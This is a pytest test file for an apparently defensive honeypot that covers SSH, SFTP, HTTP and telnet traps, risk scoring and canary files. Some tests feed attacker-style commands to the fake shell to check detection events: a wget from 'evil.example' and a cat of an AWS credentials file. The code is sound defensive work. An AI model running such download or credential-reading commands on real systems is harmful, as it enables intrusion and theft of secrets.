from __future__ import annotations

import asyncio
import errno
import sys
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import asyncssh
import pytest

from cowriex import honeyfs_seed, vfs_agent
from cowriex import vfs as vfs_mod
from cowriex.anomaly import CommandAnomalyDetector
from cowriex.commands import CommandAdapter
from cowriex.config import OutputSettings, Settings
from cowriex.hassh import HASSHDNA
from cowriex.outputs import EventBus
from cowriex.protocols import http_trap, telnet_trap
from cowriex.scoring import RiskScorer
from cowriex.sensor import fingerprint, session, ssh
from cowriex.sensor.fingerprint import _decode_alg_list, extract_hassh, load_or_create_host_key
from cowriex.sensor.limits import ConnectionLimiter
from cowriex.sensor.sftp import CowrieXSFTPServer, _CapturedUploadFile, _ReadOnlyVirtualFile
from cowriex.sensor.ssh import CowrieXSSHServer
from cowriex.sensor.tty import TTYLogger
from cowriex.vfs import VirtualFileSystem


def test_scoring_bruteforce_floor() -> None:
    scorer = RiskScorer()
    for _ in range(5):
        risk = scorer.score_event("s1", "cowriex.login.failed")
    assert risk["risk_score"] >= 40
    for _ in range(20):
        risk = scorer.score_event("s2", "cowriex.login.failed")
    assert risk["risk_score"] >= 60
    assert risk["risk_score"] <= 100


def test_anomaly_train_ensures_model() -> None:
    detector = CommandAnomalyDetector()
    detector.train()
    assert detector._sklearn_checked is True


def test_honeyfs_seed_warns_when_empty(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    empty = VirtualFileSystem()
    empty.mkdir("/")
    monkeypatch.setattr(
        VirtualFileSystem, "generate_realistic_files", classmethod(lambda cls, profile="ubuntu-22.04": empty)
    )
    monkeypatch.setattr(sys, "argv", ["honeyfs_seed.py", "--output", str(tmp_path / "empty")])
    honeyfs_seed.main()
    assert "WARNING" in capsys.readouterr().out


def test_command_combined_flags_remaining() -> None:
    assert CommandAdapter(stdin="a b\nc\n").run("wc -lw") == "2 3\n"
    assert CommandAdapter(stdin="2\n1\n2\n10\n").run("sort -nu") == "1\n2\n10\n"
    assert CommandAdapter(stdin="a\na\nb\n").run("uniq -cu") == "1 b\n"


def test_vfs_remaining_branches(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    real_read = Path.read_bytes

    def fake_read(self: Path) -> bytes:
        if self.name == "secret":
            raise OSError("denied")
        return real_read(self)

    honey = tmp_path / "honey"
    honey.mkdir()
    (honey / "ok").write_bytes(b"ok")
    (honey / "secret").write_bytes(b"secret")
    monkeypatch.setattr(Path, "read_bytes", fake_read)
    loaded = VirtualFileSystem.from_honeyfs(str(honey))
    assert loaded.file_contents("/ok") == b"ok"
    assert loaded.file_contents("/secret") == b""

    unknown_level = VirtualFileSystem.for_deception("minimal")
    assert unknown_level.isfile("/etc/passwd")
    assert "/root/.ssh/id_rsa" not in unknown_level._entries
    no_canary = VirtualFileSystem.for_deception("full", seed_canary_keys=False)
    for path in VirtualFileSystem.CANARY_PATHS:
        assert path not in no_canary._entries

    prepared = VirtualFileSystem()
    prepared.mkdir("/")
    calls: list[tuple[str, str]] = []
    monkeypatch.setattr(
        VirtualFileSystem,
        "from_pickle",
        lambda path, profile="ubuntu-22.04": calls.append(("pickle", path)) or prepared,
    )
    monkeypatch.setattr(
        VirtualFileSystem,
        "from_honeyfs",
        lambda path, profile="ubuntu-22.04": calls.append(("honeyfs", path)) or prepared,
    )

    class FakePath:
        def __init__(self, value: object) -> None:
            self._value = str(value)

        @property
        def parent(self) -> FakePath:
            return FakePath(Path(self._value).parent)

        def __truediv__(self, other: str) -> FakePath:
            return FakePath(Path(self._value) / other)

        def exists(self) -> bool:
            return mode["kind"] == "pickle" and self._value.endswith("fs.pickle")

        def is_dir(self) -> bool:
            return mode["kind"] == "honeyfs" and self._value.endswith("honeyfs")

        def __str__(self) -> str:
            return self._value

    mode = {"kind": "pickle"}
    monkeypatch.setattr(vfs_mod, "Path", FakePath)
    default_pickle = VirtualFileSystem.build_default()
    assert default_pickle.isfile("/proc/cpuinfo")
    assert calls[-1][0] == "pickle"
    assert calls[-1][1].endswith("fs.pickle")

    mode["kind"] = "honeyfs"
    default_honey = VirtualFileSystem.build_default()
    assert default_honey.isfile("/proc/cpuinfo")
    assert calls[-1][0] == "honeyfs"
    assert calls[-1][1].endswith("honeyfs")


def test_fingerprint_decode_and_fallback_branches() -> None:
    assert _decode_alg_list([b"\xffa"]) == ["a"]

    class MalformedKexConn:
        _client_kexinit = b"\x14\x00"

        def __init__(self, info: dict[str, Any]) -> None:
            self.info = info

        def get_extra_info(self, name: str, default: Any = None) -> Any:
            return self.info.get(name, default)

    hassh, algos = extract_hassh(MalformedKexConn({"kex_algs": "curve25519-sha256"}))  # type: ignore[arg-type]
    assert hassh and len(hassh) == 32
    assert algos == "curve25519-sha256;unknown;unknown;none"

    class FlakyConn:
        _client_kexinit = b""

        def get_extra_info(self, name: str, default: Any = None) -> Any:
            if name in (
                "kex_algs",
                "client_kex_algs",
                "kex_algorithms",
                "enc_algs",
                "client_enc_algs",
                "encryption_algs",
                "mac_algs",
                "client_mac_algs",
                "cmp_algs",
                "client_cmp_algs",
                "compression_algs",
            ):
                raise RuntimeError("lookup failed")
            if name == "client_version":
                return "SSH-2.0-Test"
            if name == "server_version":
                return "SSH-2.0-Server"
            return default

    hassh2, algos2 = extract_hassh(FlakyConn())  # type: ignore[arg-type]
    assert hassh2 and algos2 and "client:SSH-2.0-Test" in algos2

    class BadKex:
        @property
        def algorithm(self) -> bytes:
            raise RuntimeError("kex boom")

    class KexAttrConn:
        _client_kexinit = b""
        _kex = BadKex()

        def get_extra_info(self, name: str, default: Any = None) -> Any:
            if name == "recv_cipher":
                return ["aes128-ctr"]
            return default

    hassh3, algos3 = extract_hassh(KexAttrConn())  # type: ignore[arg-type]
    assert hassh3 and algos3 == "unknown-kex;aes128-ctr;unknown;none"

    class LastResortFail:
        _client_kexinit = b""

        def get_extra_info(self, name: str, default: Any = None) -> Any:
            if name == "client_version":
                raise RuntimeError("no version")
            return default

    assert extract_hassh(LastResortFail()) == (None, None)  # type: ignore[arg-type]


async def test_fingerprint_host_key_creation_and_load(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    key_path = tmp_path / "keys" / "host_key"
    key = await load_or_create_host_key(key_path)
    assert key is not None
    assert key_path.exists()
    loaded = await load_or_create_host_key(key_path)
    assert loaded is not None

    monkeypatch.setattr(Path, "chmod", lambda self, mode: (_ for _ in ()).throw(OSError("chmod fails")))
    chmod_path = tmp_path / "keys2" / "host_key"
    assert await load_or_create_host_key(chmod_path) is not None
    assert chmod_path.exists()

    class FakeGenKey:
        def export_private_key(self) -> str:
            return "PRIVATE-KEY-STRING"

    monkeypatch.setattr(fingerprint.asyncssh, "generate_private_key", lambda algo: FakeGenKey())
    str_path = tmp_path / "keys3" / "host_key"
    await load_or_create_host_key(str_path)
    assert str_path.read_bytes() == b"PRIVATE-KEY-STRING"


class FakeSFTPEventServer:
    def __init__(self, capture: bool = True, download_dir: Path | None = None) -> None:
        self.settings = SimpleNamespace(
            honeypot=SimpleNamespace(
                enable_download_capture=capture,
                download_dir=str(download_dir) if download_dir else "",
            )
        )
        self.events: list[tuple[str, dict[str, Any]]] = []

    async def emit_event(self, eventid: str, extra: dict[str, Any]) -> None:
        self.events.append((eventid, extra))


def make_sftp_server(owner: object) -> CowrieXSFTPServer:
    server = object.__new__(CowrieXSFTPServer)
    server._server = owner  # type: ignore[assignment]
    server._fake_files = {
        "/etc/hostname": b"prod-node-01\n",
        "/root/notes.txt": b"backup schedule: 02:00 UTC daily\n",
        "/root/.aws/credentials": b"[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\n",
    }
    return server


async def test_sftp_upload_and_virtual_file_branches(tmp_path: Path) -> None:
    owner = FakeSFTPEventServer(True, tmp_path / "dl")
    upload = _CapturedUploadFile(owner, "/root/up.txt", max_bytes=4)  # type: ignore[arg-type]
    assert upload.seek(0) == 0
    assert upload.write(b"abcdef") == 6
    assert upload.write(b"zz") == 2
    upload.seek(0)
    assert upload.read() == b"abcd"
    attrs = upload.stat()
    assert attrs.size == 4
    assert upload.setstat(attrs) is None
    assert upload.flush() is None
    upload.close()
    await asyncio.sleep(0)
    assert upload.write(b"z") == 0
    upload.close()
    assert owner.events and owner.events[0][0] == "cowriex.session.file_upload"

    disabled = FakeSFTPEventServer(False, tmp_path / "dl-disabled")
    disabled_upload = _CapturedUploadFile(disabled, "/x", max_bytes=10)  # type: ignore[arg-type]
    disabled_upload.write(b"abc")
    disabled_upload.close()
    await asyncio.sleep(0)
    assert disabled.events == []
    assert not (tmp_path / "dl-disabled").exists()

    none_sftp = make_sftp_server(None)
    with pytest.raises(asyncssh.SFTPPermissionDenied):
        none_sftp.open(b"/tmp/x", asyncssh.FXF_WRITE, None)  # type: ignore[arg-type]
    with pytest.raises(asyncssh.SFTPNoSuchFile):
        none_sftp.open(b"/nope", asyncssh.FXF_READ, None)  # type: ignore[arg-type]

    sftp_server = make_sftp_server(owner)
    handle = sftp_server.open(b"/root/.aws/credentials", asyncssh.FXF_READ, None)  # type: ignore[arg-type]
    await asyncio.sleep(0)
    assert sftp_server.open(b"/tmp/up", asyncssh.FXF_WRITE, None)  # type: ignore[arg-type]
    assert sftp_server.lstat(b"/etc/hostname").size > 0
    assert sftp_server.fstat(_ReadOnlyVirtualFile(b"abc")).size == 3
    assert sftp_server.realpath(b"") == b"/root"
    assert sftp_server.realpath(b".") == b"/root"
    assert sftp_server.realpath(b"/root/.") == b"/root"
    assert sftp_server.realpath(b"notes.txt") == b"/root/notes.txt"
    assert sftp_server.listdir(b"/tmp") == []
    with pytest.raises(asyncssh.SFTPNoSuchFile):
        sftp_server.listdir(b"/nope")
    assert sftp_server.mkdir(b"/x", None) is None  # type: ignore[arg-type]
    with pytest.raises(asyncssh.SFTPPermissionDenied):
        sftp_server.rmdir(b"/x")
    assert any(event_id == "cowriex.honeytoken.access" for event_id, _ in owner.events)
    assert handle.read()

    read_only = _ReadOnlyVirtualFile(b"abc")
    assert read_only.read() == b"abc"
    read_only.seek(0)
    read_only.close()
    assert read_only.flush() is None
    with pytest.raises(OSError) as exc:
        read_only.write(b"x")
    assert exc.value.errno == errno.EROFS


class FakeSSHChan:
    def __init__(self, fail_write: bool = False) -> None:
        self.writes: list[str] = []
        self.exits: list[int] = []
        self.fail_write = fail_write
        self.encoding: str | None = None

    def write(self, data: str) -> None:
        if self.fail_write:
            raise RuntimeError("write failed")
        self.writes.append(data)

    def exit(self, status: int = 0) -> None:
        self.exits.append(status)

    def set_encoding(self, encoding: str | None) -> None:
        self.encoding = encoding

    def get_extra_info(self, name: str, default: Any = None) -> Any:
        return default


class FakeSessionServer:
    def __init__(self, settings: Settings) -> None:
        self.settings = settings
        self.username = "root"
        self.src_ip = "1.2.3.4"
        self.anomaly_detector: Any = None
        self.events: list[tuple[str, dict[str, Any]]] = []
        self._tty_logger = TTYLogger("session-test", log_dir=None)

    async def emit_event(self, eventid: str, extra: dict[str, Any]) -> None:
        self.events.append((eventid, extra))


async def test_session_edge_branches(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    settings = Settings()
    settings.honeypot.banner_delay = 0.001
    settings.honeypot.tty_log_dir = str(tmp_path / "tty")
    server = FakeSessionServer(settings)
    sess = session.CowrieXSession(server)  # type: ignore[arg-type]
    assert sess.subsystem_requested("other") is False
    assert sess.eof_received() is False

    chan = FakeSSHChan()
    sess.chan = chan  # type: ignore[assignment]
    await sess._send_welcome()
    assert any("Welcome to" in write for write in chan.writes)
    assert any("@" in write and ("#" in write or "$" in write) for write in chan.writes)

    async def fake_execute(cmd: str) -> str:
        return "partial"

    sess._execute_command = fake_execute  # type: ignore[method-assign]
    await sess._handle_exec("x")
    assert "partial\r\n" in "".join(chan.writes)
    assert chan.exits == [0]
    del sess._execute_command

    sess.data_received(b"\x00" * 200, 0)  # type: ignore[arg-type]
    await asyncio.sleep(0)
    assert any(event_id == "cowriex.session.fuzz" for event_id, _ in server.events)

    chan.writes.clear()
    sess.data_received("\r", 0)  # type: ignore[arg-type]
    assert "\r\n" in chan.writes

    sess._buffer = "ab"
    chan.writes.clear()
    sess.data_received("\x7f", 0)  # type: ignore[arg-type]
    assert sess._buffer == "a"
    assert "\b \b" in chan.writes
    sess._buffer = ""
    sess.data_received("\x7f", 0)  # type: ignore[arg-type]
    assert sess._buffer == ""

    sess._buffer = "abc"
    chan.writes.clear()
    sess.data_received("\x03", 0)  # type: ignore[arg-type]
    assert sess._buffer == ""
    assert "^C\r\n" in chan.writes

    exits_before = len(chan.exits)
    sess.data_received("\x04", 0)  # type: ignore[arg-type]
    assert len(chan.exits) == exits_before + 1

    sess.chan = FakeSSHChan(fail_write=True)  # type: ignore[assignment]
    sess._write("x")
    sess.chan = None
    sess._write("x")

    sess.chan = FakeSSHChan()  # type: ignore[assignment]
    sess._execute_command = fake_execute  # type: ignore[method-assign]
    await sess._run_interactive("cmd")
    assert "partial\r\n" in "".join(sess.chan.writes)  # type: ignore[union-attr]
    chan2 = sess.chan
    assert isinstance(chan2, FakeSSHChan)
    chan2.writes.clear()
    await sess._run_interactive("exit")
    assert "logout\r\n" in chan2.writes
    assert chan2.exits == [0]
    del sess._execute_command

    class BadAnomaly:
        def score(self, command: str) -> dict[str, Any]:
            raise RuntimeError("anomaly failed")

    server.anomaly_detector = BadAnomaly()
    await sess._execute_command("id")
    assert any(event_id == "cowriex.command.input" for event_id, _ in server.events)
    server.anomaly_detector = None

    server.events.clear()
    await sess._execute_command("wget http://evil.example/a.sh")
    assert any(event_id == "cowriex.session.file_download" for event_id, _ in server.events)

    server.events.clear()
    await sess._execute_command("cat /root/.aws/credentials")
    assert any(event_id == "cowriex.honeytoken.access" for event_id, _ in server.events)

    monkeypatch.setattr(vfs_agent.random, "uniform", lambda a, b: 0.0)
    server.events.clear()
    output = await sess._execute_command("notacommand")
    assert "command not found" in output
    assert any(event_id == "cowriex.command.output" for event_id, _ in server.events)

    assert sess._try_local_command("ls | head") is None
    assert sess._try_local_command("   ") == ""
    assert sess._try_local_command("notacommand") is None
    sess._command_fs = object()  # type: ignore[assignment]
    assert sess._try_local_command("cat /x") is None
    await sess.vfs_agent.close()


class FakeBus:
    def __init__(self) -> None:
        self.events: list[dict[str, Any]] = []

    async def emit(self, event: dict[str, Any]) -> None:
        self.events.append(event)


class FakeSSHConn:
    def __init__(self, info: dict[str, Any] | None = None, peer: tuple[str, int] | None = ("1.2.3.4", 5555)) -> None:
        self.info = info or {}
        self.peer = peer
        self.closed = False

    def get_extra_info(self, name: str, default: Any = None) -> Any:
        if name == "peername":
            return self.peer
        return self.info.get(name, default)

    def close(self) -> None:
        self.closed = True


async def test_ssh_server_edge_branches(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    settings = Settings()
    settings.honeypot.enable_tty_log = False
    settings.honeypot.tty_log_dir = str(tmp_path / "tty")
    bus = FakeBus()
    scorer = RiskScorer()
    dna = HASSHDNA()
    limiter = ConnectionLimiter(max_per_ip=0, max_total=10)
    server = CowrieXSSHServer(settings, bus, scorer, dna, limiter)  # type: ignore[arg-type]
    conn = FakeSSHConn()
    server.connection_made(conn)  # type: ignore[arg-type]
    assert conn.closed
    assert server._accepted is False

    captured: list[str] = []
    monkeypatch.setattr(server, "_capture_hassh", lambda: captured.append("called"))
    server.conn = conn  # type: ignore[assignment]
    server.connection_lost(None)
    await asyncio.sleep(0)
    assert captured == ["called"]
    assert any(event["eventid"] == "cowriex.session.closed" for event in bus.events)

    server2 = CowrieXSSHServer(settings, bus, scorer, dna, ConnectionLimiter())  # type: ignore[arg-type]
    server2._capture_hassh()
    assert server2.hassh is None

    def boom(conn_obj: object) -> tuple[str | None, str | None]:
        raise RuntimeError("extract failed")

    monkeypatch.setattr(ssh, "extract_hassh", boom)
    server2.conn = FakeSSHConn(info={"client_version": "SSH-2.0-X"})  # type: ignore[assignment]
    server2._capture_hassh()
    assert server2.client_version == "SSH-2.0-X"
    assert server2.hassh is None

    kbd_called: list[str] = []
    monkeypatch.setattr(server2, "_capture_hassh", lambda: kbd_called.append("kbd"))
    challenge = server2.get_kbdint_challenge("root", "", "")
    assert kbd_called == ["kbd"]
    assert challenge[3] == [("Password: ", False)]

    class BadKey:
        def get_algorithm(self) -> str:
            raise RuntimeError("alg failed")

        def get_fingerprint(self) -> str:
            raise RuntimeError("fp failed")

    assert server2.validate_public_key("root", BadKey()) is False  # type: ignore[arg-type]
    await asyncio.sleep(0)

    geo_server = CowrieXSSHServer(settings, bus, scorer, dna, ConnectionLimiter())  # type: ignore[arg-type]
    geo_server.src_ip = "8.8.8.8"
    geo_server.username = "root"
    settings.fingerprinting.geoip_db_path = "/fake.mmdb"

    def geo_fail(ip: str, db_path: str) -> dict[str, str]:
        raise RuntimeError("geo failed")

    monkeypatch.setattr(ssh, "geo_enrich", geo_fail)
    await geo_server.emit_event("cowriex.test", {})
    assert "geo" not in bus.events[-1]

    monkeypatch.setattr(ssh, "geo_enrich", lambda ip, path: {"country_code": "US"})
    await geo_server.emit_event("cowriex.test2", {})
    assert bus.events[-1]["geo"] == {"country_code": "US"}


class FakeHTTPReader:
    def __init__(self, raise_read: bool = False, head_raises: bool = False) -> None:
        self.raise_read = raise_read
        self.head_raises = head_raises

    async def read(self, size: int) -> bytes:
        if self.raise_read:
            raise TimeoutError("read timeout")
        return b""

    async def readuntil(self, separator: bytes) -> bytes:
        if self.head_raises:
            raise RuntimeError("readuntil failed")
        return b"GET / HTTP/1.1\r\n\r\n"

    async def readexactly(self, size: int) -> bytes:
        return b""


class FakeHTTPWriter:
    def __init__(self, fail_write: bool = False, fail_wait: bool = False) -> None:
        self.fail_write = fail_write
        self.fail_wait = fail_wait
        self.closed = False
        self.writes: list[bytes] = []

    def get_extra_info(self, name: str, default: Any = None) -> Any:
        return ("1.2.3.4", 1234) if name == "peername" else default

    def write(self, data: bytes) -> None:
        if self.fail_write:
            raise RuntimeError("write failed")
        self.writes.append(data)

    async def drain(self) -> None:
        return None

    def close(self) -> None:
        self.closed = True

    async def wait_closed(self) -> None:
        if self.fail_wait:
            raise RuntimeError("wait_closed failed")


async def test_http_trap_exception_branches() -> None:
    bus = EventBus(OutputSettings(jsonl_enabled=False, console_enabled=False))
    scorer = RiskScorer()

    limiter = ConnectionLimiter(max_per_ip=0, max_total=10)
    rejected_writer = FakeHTTPWriter(fail_write=True, fail_wait=True)
    await http_trap._handle_client(
        FakeHTTPReader(raise_read=True),  # type: ignore[arg-type]
        rejected_writer,  # type: ignore[arg-type]
        bus,
        scorer,
        65536,
        limiter,
    )
    assert rejected_writer.closed

    limiter2 = ConnectionLimiter(max_per_ip=10, max_total=10)
    error_writer = FakeHTTPWriter(fail_wait=True)
    await http_trap._handle_client(
        FakeHTTPReader(head_raises=True),  # type: ignore[arg-type]
        error_writer,  # type: ignore[arg-type]
        bus,
        scorer,
        65536,
        limiter2,
    )
    assert error_writer.closed
    assert limiter2.total == 0
    await bus.close()


class FakeTelnetReader:
    async def readuntil(self, separator: bytes) -> bytes:
        raise TimeoutError("idle")


class FakeTelnetWriter:
    def __init__(self, fail_wait: bool = False) -> None:
        self.fail_wait = fail_wait
        self.closed = False
        self.writes: list[bytes] = []

    def get_extra_info(self, name: str, default: Any = None) -> Any:
        return ("1.2.3.4", 5555) if name == "peername" else default

    def write(self, data: bytes) -> None:
        self.writes.append(data)

    async def drain(self) -> None:
        return None

    def close(self) -> None:
        self.closed = True

    async def wait_closed(self) -> None:
        if self.fail_wait:
            raise RuntimeError("wait failed")


async def test_telnet_trap_exception_branches() -> None:
    settings = Settings()
    bus = EventBus(OutputSettings(jsonl_enabled=False, console_enabled=False))
    scorer = RiskScorer()

    rejected = FakeTelnetWriter(fail_wait=True)
    await telnet_trap._handle_client(
        FakeTelnetReader(),  # type: ignore[arg-type]
        rejected,  # type: ignore[arg-type]
        settings,
        bus,
        scorer,
        ConnectionLimiter(max_per_ip=0, max_total=10),
    )
    assert rejected.closed

    failed = FakeTelnetWriter(fail_wait=True)
    limiter = ConnectionLimiter(max_per_ip=10, max_total=10)
    await telnet_trap._handle_client(
        FakeTelnetReader(),  # type: ignore[arg-type]
        failed,  # type: ignore[arg-type]
        settings,
        bus,
        scorer,
        limiter,
    )
    assert failed.closed
    assert limiter.total == 0
    await bus.close()
